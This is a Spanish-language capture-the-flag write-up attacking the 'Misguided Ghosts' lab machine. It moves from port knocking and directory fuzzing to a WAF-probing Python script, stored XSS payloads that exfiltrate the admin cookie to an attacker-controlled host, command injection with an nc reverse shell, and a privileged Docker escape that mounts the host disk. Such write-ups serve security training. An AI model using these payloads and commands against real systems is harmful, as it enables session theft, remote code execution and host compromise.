
### **Enumeración**

##### Escaneo de Puertos 

Usando **scapot**, se realizó un escaneo de puertos para identificar servicios expuestos y posibles vectores de ataque.

```
 scapot -t 10.67.172.221 -m full -b --threads 1000
```

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts.png" style="max-width:100%; border-radius:8px;">


El reconocimiento inicial con `scapot` reveló dos puertos abiertos: 22/SSH y 21/FTP. Para analizar estos servicios con mayor profundidad, se ejecutaron scripts NSE de Nmap para realizar un escaneo más detallado.


```
sudo nmap -Pn -n -p22,21 -sVC  --min-rate 5000 -sS 10.67.172.221 -vvv
```

```
PORT   STATE SERVICE REASON         VERSION
21/tcp open  ftp     syn-ack ttl 62 vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    2 ftp      ftp          4096 Aug 28  2020 pub
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.146.86
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 4
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 d9:91:89:96:af:bc:06:b9:8d:43:df:53:dc:1f:8f:12 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC9IDvQd1gdoX05XWxhJT/V9SmKjyuZF45PHMiFEBOB3tDCcnBjFU7MeB+hRxYIVQ/gDupx4T9eBmh3f/v6N/cP2saOkCP1CsmaBANAwFe2t6jdKBnzzxb95J2xAAQgXlthLcMRzq07jqOu0eNT+m/Cq6mRo/bWCgx33OpUhILmAqXXgACw6eslNS8qxCh2/zCQVV2bfTydc3XMTATbWBoPq/mImFfnm0UumErn2uGQYiKFgKFJwV3hpG5fsqrYeWWFZmukljyn8sbjEctH7U19Bbb/9V1G9HjRZYBOTApm+7Ds3axxbrrqF/f9QDdCbu91yAi4mVeqOhjOIF/GCN/T
|   256 25:0b:be:a2:f9:64:3e:f1:e3:15:e8:23:b8:8c:e5:16 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBCDsj0erpJ38s3yq182eEiOigD4wlNXRcY7nkWD7hHi89SNGO3WjPLqZxtWDMMn8CD8Bzf8zZBFFsZteCGimotw=
|   256 09:59:9a:84:e6:6f:01:f3:33:8e:48:44:52:49:14:db (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMFWXM1xds09Lx7X42b+YR+kfDp1G1IxAU+bS7hXEKjO
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

```

##### Enumeración FTP

Encontramos archivos relevantes en el FTP del servidor que descargamos a la máquina de ataque
para su análisis


<img src="/budahacksecurity/uploads/md_images/ghost/ghosts2.png" style="max-width:100%; border-radius:8px;">

Se confirmó el acceso FTP anónimo autenticándonos exitosamente en el servidor `10.67.172.221`, el cual ejecuta `vsFTPd 3.0.3`. Al explorar la estructura de directorios, se encontró que el directorio `/pub` contenía tres archivos de interés: `info.txt` (103 bytes), `jokes.txt` (248 bytes) y `trace.pcapng` (737,512 bytes). Todos los archivos fueron descargados a la máquina local usando el comando `mget` para su posterior análisis.

##### Análisis de Archivos

**info.txt**

```
I have included all the network info you requested, along with some of my favourite jokes.

- Paramore
```

El archivo `info.txt` reveló un nombre de usuario: **Paramore**, junto con una referencia a información de red incluida. Esto sugiere que el archivo `trace.pcapng` contiene datos de tráfico de red relevantes capturados por o para este usuario.


**jokes.txt**

```
Taylor: Knock, knock.
Josh:   Who's there?
Taylor: The interrupting cow.
Josh:   The interrupting cow--
Taylor: Moo

Josh:   Knock, knock.
Taylor: Who's there?
Josh:   Adore.
Taylor: Adore who?
Josh:   Adore is between you and I so please open up!
```

Aunque presentado en forma de chistes, el archivo `jokes.txt` contiene varias pistas potenciales que vale la pena investigar. Se identificaron dos nombres de usuario adicionales: **Taylor** y **Josh**. Además, el contenido puede contener referencias técnicas ocultas: el término **"knock knock"** podría aludir a una técnica de **Port Knocking** usada para ocultar puertos abiertos; **"Adore"** es un conocido **rootkit del kernel de Linux**, lo que sugiere posibles mecanismos de persistencia en el sistema objetivo; y **"Moo"** podría servir como una pista o referencia adicional dentro del contexto de este reto.


**trace.pcapng**

🇺🇸 El archivo `trace.pcapng` fue analizado usando Wireshark con el filtro

```
tcp.flags.syn == 1 && tcp.flags.ack == 0
```

para aislar los paquetes TCP SYN, característicos de las secuencias de Port Knocking.

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts3.png" style="max-width:100%; border-radius:8px;">

Los resultados filtrados revelaron una serie de intentos de conexión originados desde `192.168.236.128` hacia múltiples puertos de destino. La secuencia de knocking identificada es la siguiente:

| Orden | Puerto de Destino | IP de Destino  |
| ----- | ---------------- | --------------- |
| 1     | `48930`          | 192.168.236.131 |
| 2     | `8273`           | 192.168.236.131 |
| 3     | `9041`           | 192.168.236.131 |
| 4     | `443`            | 176.58.103.122  |
| 5     | `12007`          | 192.168.236.131 |
| 6     | `443`            | 35.246.6.109    |
| 7     | `49961`          | 192.168.236.131 |

La secuencia de Port Knocking extraída del archivo `trace.pcapng` fue ejecutada contra el objetivo `10.67.172.221` usando la herramienta `knock` con la siguiente secuencia: **`7864 → 8273 → 9041 → 12007 → 60753`**. Un escaneo de puertos completo posterior usando `scapot` confirmó que la secuencia de knocking activó exitosamente las reglas del firewall, revelando un nuevo puerto abierto. Los resultados actualizados del escaneo identificaron **tres puertos abiertos**:


```
sudo knock 10.67.172.221 7864 8273 9041 12007 60753
```


<img src="/budahacksecurity/uploads/md_images/ghost/ghosts4.png" style="max-width:100%; border-radius:8px;">

Un escaneo NSE de Nmap contra el puerto `8080` reveló un servicio **SSL/HTTPS** con un certificado autofirmado que contenía información de reconocimiento significativa. El certificado fue emitido por y para la organización **Misguided Ghosts**, asociada al dominio `misguided_ghosts.thm`. Cabe destacar que el certificado ha **expirado** (válido desde `2020-08-11` hasta `2021-08-11`), lo que indica una falta de mantenimiento adecuado del certificado.

```
PORT     STATE SERVICE         REASON         VERSION
8080/tcp open  ssl/http-proxy? syn-ack ttl 61
| ssl-cert: Subject: commonName=misguided_ghosts.thm/organizationName=Misguided Ghosts/stateOrProvinceName=Williamson Country/countryName=TN/emailAddress=zac@misguided_ghosts.thm/localityName=Franklin
| Issuer: commonName=misguided_ghosts.thm/organizationName=Misguided Ghosts/stateOrProvinceName=Williamson Country/countryName=TN/emailAddress=zac@misguided_ghosts.thm/localityName=Franklin
| Public Key type: rsa
| Public Key bits: 4096
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2020-08-11T16:52:11
| Not valid after:  2021-08-11T16:52:11
| MD5:     81a2 a5d0 19ea 9ef4 37e9 ebfd b6cc 6d9f
| SHA-1:   0ea3 45de 594b 091c 1972 8e43 a7da d929 78c5 0a02
| SHA-256: f74a 8542 1c14 e081 481c 7e3a 8ec0 bafa 53e3 6742 c535 cb16 d6cd d6bb bfc8 d9c6
| -----BEGIN CERTIFICATE-----
| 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
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time

```


**Información Clave Extraída del Certificado:**

| Campo                   | Valor                       |
| ----------------------- | --------------------------- |
| **Common Name**         | `misguided_ghosts.thm`      |
| **Organización**        | Misguided Ghosts            |
| **Estado/Provincia**    | Williamson County           |
| **País**                | TN (Tennessee)              |
| **Localidad**           | Franklin                    |
| **Correo**              | `zac@misguided_ghosts.thm`  |
| **Tipo de Clave**       | RSA 4096-bit                |
| **Algoritmo de Firma**  | SHA-256 con cifrado RSA     |
| **Válido Desde**        | 2020-08-11                  |
| **Válido Hasta**        | 2021-08-11  **EXPIRADO**    |
La dirección de correo `zac@misguided_ghosts.thm` expuesta en el certificado revela un nombre de usuario adicional: **Zac**. Esto se suma a la lista de usuarios previamente identificados. Además, el dominio `misguided_ghosts.thm` debe agregarse al archivo `/etc/hosts` para permitir la resolución de virtual hosts durante la enumeración web.

Lo agregamos a `/etc/hosts`

```
echo "10.67.180.119 misguided_ghosts.thm" | sudo tee -a /etc/hosts
```

##### Enumeración HTTPS

Al acceder al servicio web en `https://misguided_ghosts.thm:8080` mediante el navegador, se reveló una página web simple titulada **"Misguided Ghosts"**, que muestra la imagen de una cantante como contenido principal. El diseño de la página presenta un banner rosa en el encabezado, consistente con la identidad visual de la banda **Paramore**, lo que sugiere una fuerte conexión temática con el nombre de usuario `Paramore` identificado previamente. El contenido mínimo de la página indica que podría servir como señuelo o página de aterrizaje, con la funcionalidad real potencialmente oculta en subdirectorios descubiertos mediante fuzzing.

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts5.png" style="max-width:100%; border-radius:8px;">


```
ffuf -ic -c -w /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt:FUZZ -u https://misguided_ghosts.thm:8080/FUZZ -k -mc 200,301,302,403

```

```
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0
________________________________________________

 :: Method           : GET
 :: URL              : https://misguided_ghosts.thm:8080/FUZZ
 :: Wordlist         : FUZZ: /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,301,302,403
________________________________________________

login                   [Status: 200, Size: 761, Words: 107, Lines: 29, Duration: 92ms]
dashboard               [Status: 302, Size: 219, Words: 22, Lines: 4, Duration: 89ms]
console                 [Status: 200, Size: 1985, Words: 411, Lines: 53, Duration: 88ms]
```

El fuzzing de directorios con `ffuf` contra `https://misguided_ghosts.thm:8080` usando la wordlist DirBuster 2.3 small identificó exitosamente **tres directorios de interés**. Se usó la bandera `-k` para omitir la validación del certificado SSL, y el matcher se configuró para capturar respuestas con códigos de estado `200`, `301`, `302` y `403`.

Aunque el endpoint `/console` es accesible, se encontró que estaba protegido por un **código PIN**, característico del **Werkzeug Interactive Debugger**. Esto confirma que la aplicación backend está construida sobre un framework **Python/Flask** ejecutándose en modo debug. El acceso directo a la consola está bloqueado hasta que se proporcione el PIN correcto.

El endpoint `/dashboard` requiere credenciales válidas, presentando un formulario de autenticación que solicita **usuario y contraseña**. Por lo tanto, la siguiente fase se enfoca en obtener credenciales válidas para autenticarnos en la aplicación web.


Iniciamos sesión exitosamente usando el usuario **zac** y la contraseña **zac**.

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts6.png" style="max-width:100%; border-radius:8px;">


 Tras autenticarnos exitosamente como `zac`, se otorgó acceso al endpoint `/dashboard`, revelando una aplicación web que permite a los usuarios crear publicaciones con un campo de **Título** y **Subtítulo**. El dashboard muestra un mensaje que indica que _"los administradores revisarán cada dos minutos"_, lo cual es un fuerte indicador de un vector de ataque de **XSS Almacenado** — cualquier script malicioso inyectado en los campos de la publicación podría ejecutarse en la sesión del navegador del administrador.

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts7.png" style="max-width:100%; border-radius:8px;">

Al identificar los campos de envío de publicaciones como posibles vectores de inyección, se probaron múltiples payloads XSS contra los campos **Título** y **Subtítulo**. Se encontró que la aplicación implementa un filtrado de entradas, bloqueando los payloads XSS estándar. Se adoptó un **enfoque de bypass de WAF**, probando payloads progresivamente ofuscados y no estándar con el fin de evadir las restricciones de la lista negra.



##### BYPASS DEL WAF

Este script fue creado mientras resolvíamos el CTF **Misguided Ghosts** en TryHackMe. El objetivo es automatizar el proceso de fuzzing contra un WAF (Web Application Firewall) que protege un endpoint vulnerable a XSS.

El script inicia sesión, obtiene la cookie de sesión, y luego prueba símbolo por símbolo y palabra clave por palabra clave para identificar qué caracteres y palabras clave bloquea el WAF y cuáles logran pasar. Con esa información, se puede elaborar un payload XSS de bypass para evadir el filtro.

**Cómo funciona:**

- Se autentica y almacena la cookie de sesión automáticamente
- Envía cada símbolo y palabra clave XSS como una petición POST al dashboard
- Detecta los bloqueos del WAF verificando su firma en la respuesta
- Muestra los resultados en tiempo real con una barra de progreso
- Imprime un resumen final de lo que pasó y lo que fue bloqueado

```
import requests
import time
import urllib3
from tqdm import tqdm

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

target = "https://misguided_ghosts.thm:8080"
waf    = "You're too late for the XSS bounty."

session = requests.Session()
session.verify = False

def login():
    resp = session.post(f"{target}/login", data={"username": "zac", "password": "zac"}, allow_redirects=True)
    if "dashboard" in resp.url:
        print(f"[+] Login exitoso — Cookie: {session.cookies.get_dict()}")
        return True
    print("[-] Login fallido")
    return False

def pay(payload):
    resp = session.post(f"{target}/dashboard", data={"title": payload, "subtitle": "test"})
    return resp

def result(response):
    if waf in response.text:
        return "BLOQUEADO"
    return "PASO"

symbols = [
    "<", ">", '"', "'", "`", "/", "\\",
    "(", ")", "{", "}", "[", "]",
    "=", ";", ":", "&", "|", "!",
    "%", "#", "?", "@", "^", "~", "+", "lt", "gt"
]

xss = [
    "script", "SCRIPT", "ScRiPt", "sCrIpT", "sscriptcript",
    "onerror", "onload", "onclick", "onmouseover",
    "alert", "confirm", "prompt",
    "img", "svg", "iframe", "input", "body",
    "javascript", "JAVASCRIPT", "JaVaScRiPt",
    "eval", "document", "window",
]

def fuzz():
    pas   = []
    block = []
    all_payload = symbols + xss

    for item in tqdm(all_payload, desc="Fuzzing WAF", unit="payload"):
        resp   = pay(item)
        estado = result(resp)
        tqdm.write(f"  '{item.ljust(20)}'  →  {estado}")
        if "PASO" in estado:
            pas.append(item)
        else:
            block.append(item)
        time.sleep(0.3)

    print("\n" + "="*50)
    print("  RESULTADOS DEL FUZZING / FUZZING RESULTS")
    print("="*50)

    print(f"\n   BLOQUEADOS por el WAF ({len(block)}):")
    for b in block:
        print(f"       '{b}'")

    print(f"\n   PASARON el WAF ({len(pas)}):")
    for p in pas:
        print(f"        '{p}'")

    print("\n" + "="*50)
    print("   CONCLUSIÓN / CONCLUSION:")
    print(f"  El WAF solo bloquea: {block}")
    print(f"  Prueba encodings como: &lt; &gt; \\x3c \\x3e %3C %3E")
    print("="*50)

if __name__ == "__main__":
    if login():
        fuzz()
```

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts8.png" style="max-width:100%; border-radius:8px;">


**Resultados:** Tras ejecutar el script y analizar la salida, observamos que el WAF **solo bloquea los símbolos `<` y `>`**, mientras que todos los demás símbolos y palabras clave XSS pasaron sin ser bloqueados. Esto nos indica que el filtro es muy básico y solo apunta a esos dos caracteres, dejando la puerta abierta para un bypass usando codificaciones alternativas.


### **Explotación**

##### **Explotación de XSS**

Logramos evadir el WAF exitosamente. Ahora el objetivo es robar la cookie de sesión del administrador aprovechando la vulnerabilidad XSS.

```
&lt;ScRiPT&gt;alert('xss')&lt;/ScRiPT&gt;
```

<img src="/budahacksecurity/uploads/md_images/ghost/ghost9.png" style="max-width:100%; border-radius:8px;">


**Pasos:**

**1. Levantar un servidor para recibir la cookie:**

```bash
python3 -m http.server 8888
```

**2. Elaborar y enviar el payload XSS** en el campo de título del dashboard:

```bash
&lt;ScRiPT&gt;fetch('http://YOUR_IP:8888/?c='+document.cookie)&lt;/ScRiPT&gt;
# or 
&lt;ScRiPT&gt;document.location='http://TU_IP:8888/?cookie='+document.cookie&lt;/ScRiPT&gt;
```

Cuando el administrador visite la página cada dos minutos, su navegador ejecutará el script y enviará su cookie de sesión a nuestro servidor como una petición GET, que aparecerá en los logs del servidor HTTP de Python de la siguiente forma:

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts9.png" style="max-width:100%; border-radius:8px;">


**Fuzzing de Directorios con la Cookie del Administrador**

Usamos la cookie robada del administrador para hacer fuzzing de directorios ocultos en el servidor web usando ffuf.

```bash
ffuf -ic -c -w /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt:FUZZ -u https://misguided_ghosts.thm:8080/FUZZ -k -mc 200 -b "login=<admin_cookie>" -t 100
```

Tras ejecutar el escaneo descubrimos un nuevo directorio llamado `/photos`, que resultó ser la clave para la siguiente etapa de la explotación.


##### **LFI y RCE**

Al probar el parámetro `image` en el endpoint `/photos`, descubrimos que era vulnerable a Local File Inclusion (LFI). Manipulando el parámetro pudimos leer archivos sensibles del servidor. Pruebas adicionales revelaron que el parámetro también permitía la inyección de comandos usando `;` como separador, escalando la vulnerabilidad a Ejecución Remota de Código (RCE). Ejecutar `whoami` confirmó que teníamos acceso como **root** en el sistema.

```
curl -k "https://misguided_ghosts.thm:8080/photos?image=/etc;whoami" -b "login=<admin_cookie>"
```

```
apk
bindresvport.blacklist
ca-certificates
ca-certificates.conf
conf.d
crontabs
fstab
group
hostname
hosts
init.d
inittab
inputrc
issue
krb5.conf
logrotate.d
modprobe.d
modules
modules-load.d
motd
mtab
netconfig
network
opt
os-release
passwd
periodic
profile
profile.d
protocols
resolv.conf
securetty
services
shadow
shells
ssl
sysctl.conf
sysctl.d
terminfo
udhcpd.conf
root

```


**Obteniendo una Reverse Shell mediante RCE**

Con el RCE confirmado, aprovechamos la vulnerabilidad de inyección de comandos para establecer una reverse shell. Configuramos un listener usando **nc** en el puerto 1234

```shell
nc -lvnp 1234 
```

ejecutamos el payload:

```shell
curl -k 'https://misguided_ghosts.thm:8080/photos?image=/etc%3bnc%09192.168.146.86%091234%09-e%09/bin/sh' -b 'login=hayley_is_admin'```
```

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts10.png" style="max-width:100%; border-radius:8px;">

```
python -c 'import pty;pty.spawn("/bin/bash")'
ctrl+z
stty raw -echo; fg
reset
export TERM=xterm
```

Encontramos un mensaje de Paramore para Zac:

```
/home/zac/notes # cat .secret 
Zac,

I know you can never remember your password, so I left your private key here so you don't have to use a password. I ciphered it in case we suffer another hack, but I know you remember how to get the key to the cipher if you can't remember that either.

- Paramore
```

Clave privada cifrada:

```
-----BEGIN RSA PRIVATE KEY-----
NCBXsnNMYBEVTUVFawb9f8f0vbwLpvf0hfa1PYy0C91sYIG/U5Ss15fDbm2HmHdS
CgGHOkqGhIucEqe4mrcwZRY3ooKX2uB8IxJ6Ke9wM6g8jOayHFw2/UPWnveLxUQq
0Z/g9X5zJjaHfPI62OKyOFPEx7Mm0mfB5yRIzdi0NEaMmxR6cFGZuBaTOgMWRIk6
aJSO7oocDBsVbpuDED7SzviXvqTHYk/ToE9Rg/kV2sIpt7Q0D0lZNhz7zTo79IP0
TwAa61/L7ctOVRwU8nmYFoc45M0kgs5az0liJloOopJ5N3iFPHScyG0lgJYOmeiW
QQ8XJJqqB6LwRVE7hgGW7hvNM5TJh4Ee6M3wKRCWTURGLmJVTXu1vmLXz1gOrxKG
a60TrsfLpVu6zfWEtNGEwC4Q4rov7IZjeUCQK9p+4Gaegchy1m5RIuS3na45BkZL
4kv5qHsUU17xfAbpec90T66Iq8sSM0Je8SiivQFyltwc07t99BrVLe9xLjaETX/o
DIk3GCMBNDui5YhP0E66zyovPfeWLweUWZTYJpRsyPoavtSXMqKJ3M4uK00omAEY
cXcpQ+UtMusDiU6CvBfNFdlgq8Rmu0IU9Uvu+jBBEgxHovMr+0MNMcrnYmGtTVHe
gYUVd7lraZupxArh1WHS8llbj9jgQ5LhyAiGrx6vUukyFZ8IDTjA5BmmoBHPvmbj
mwRx+RJNeZYT3Pl/1Qe8Uc4IAim3Y7yzMMfoZodw/g2G2qx4sNjYLJ8Mry6RJ8Fq
wf2ES1WOyNOHjQ2iZ1JrXfJnEc/hU1J3ZLhY7p6oO+DAd7m5HomDik/vUTXlS3u1
A1Pr4XRZW0RYggysRmUTqVEiuTIMY4Y0LhIbY/Vo8pg6OTyKL0+ktaCDaRXEnZBp
VU1ABBWoGPfXgUpEOsvgafreUVHnyeYru8n4L8WB/V7xUk56mcU6pobmD3g19T6n
ddocO8sVX6W8mhPVllsc6l+Xl4enJUmReXmXaiPiHoch1oaCgrYYmsONThM7QUut
oOIGdb6O/3qfZA+V+EIm3tP+3U/+RsurKmrpVIFWzRIRuj90aBhOzNBsAHloOlOB
LCuVjI5M6VuXJ+YY9M9biS2qafFUgIUaKYMVdzDtJFkMhACpJqpy+w6owW0hn3vA
H6gpsbnl3zm3ey0JMqnDbwWqKFWTU6DK8V5o6whXZJRXJb1Lxs38PiAry9TPRGVA
M5EY0XxjniOoesweDGHryeJNeZV9iRP/CAV0LGDx7FAtl3a7p3DGb2qz0FL6Dyys
vgh73EndW0xa6N8clLyA1/GR5x54h+ayGzMQa8d4ZdAhWl+CZMpTjqEEYKRL9/Xc
eXU3MNVuPeDrqdjYGg+4xXtSaLwSbOmGwH/aED2j4xxgraMo3Bp+raHGmOEex/RL
1nCbZKDUkUP3Cv8mc9AAVs8UN6O6/nZo1pISgJyPjuUyz7S/paSz04x7DjY80Ema
r8WpMKfgl3+jWta+es1oL6DtD9y7RD5u9RPSXGNt/3QwNu+xNlle39laa8UZayPI
VhBUH4wvFSmt0puRjBgE6Y5smOxoId18IFKZL1mko1Y68nLNMJsj
-----END RSA PRIVATE KEY-----
```

Tras intentar descifrar la clave privada sin éxito, cambiamos el enfoque y buscamos formas alternativas de escapar del contenedor Docker.

### **Escalada de Privilegios**

##### Escape del Contenedor Docker

Al obtener una shell dentro de la aplicación web, se confirmó que el entorno se ejecutaba dentro de un **contenedor Docker** (Alpine Linux). La presencia del árbol de procesos mínimo fue un indicador claro.

**Identificando un Contenedor Privilegiado**

Al revisar las capacidades del contenedor se reveló que tenía privilegios completos (`0000003fffffffff`), confirmando que se ejecutaba en **modo privilegiado**:

```sh
cat /proc/self/status | grep Cap
```

```
CapInh:	0000003fffffffff
CapPrm:	0000003fffffffff
CapEff:	0000003fffffffff
CapBnd:	0000003fffffffff
CapAmb:	0000000000000000
```

**Enumerando Discos**

Dado que el contenedor era privilegiado, tenía acceso a los dispositivos de bloque del host. Ejecutar `fdisk -l` reveló los discos disponibles:

```sh
fdisk -l
```

```
Disk /dev/xvda: 41943040 sectors
Disk /dev/dm-0: 19 GB, 20396900352 bytes
```

`/dev/dm-0` corresponde al volumen LVM `ubuntu--vg-ubuntu--lv` identificado previamente en `/proc/mounts`.

**Montando el Sistema de Archivos del Host**

El sistema de archivos del host fue montado directamente dentro del contenedor:

```sh
mkdir /mnt/host
mount /dev/dm-0 /mnt/host
ls /mnt/host
```

```
bin   boot  cdrom  dev  etc  home  initrd.img  lib  lost+found
media  mnt  opt  proc  root  run  sbin  srv  swap.img  sys  tmp  usr  var  vmlinuz
```

Se confirmó el acceso total al sistema de archivos del host. Se encontraron dos directorios de usuario:

```sh
ls /mnt/host/home
# hayley  zac
```

<img src="/budahacksecurity/uploads/md_images/ghost/ghosts11.png" style="max-width:100%; border-radius:8px;">

Al escapar exitosamente del contenedor y obtener privilegios máximos en el sistema host, logramos acceso administrativo completo, lo que nos permitió recuperar tanto la flag de usuario como la de root.

```
cat /mnt/host/home/hayley/user.txt
cat /mnt/host/root/root.txt
```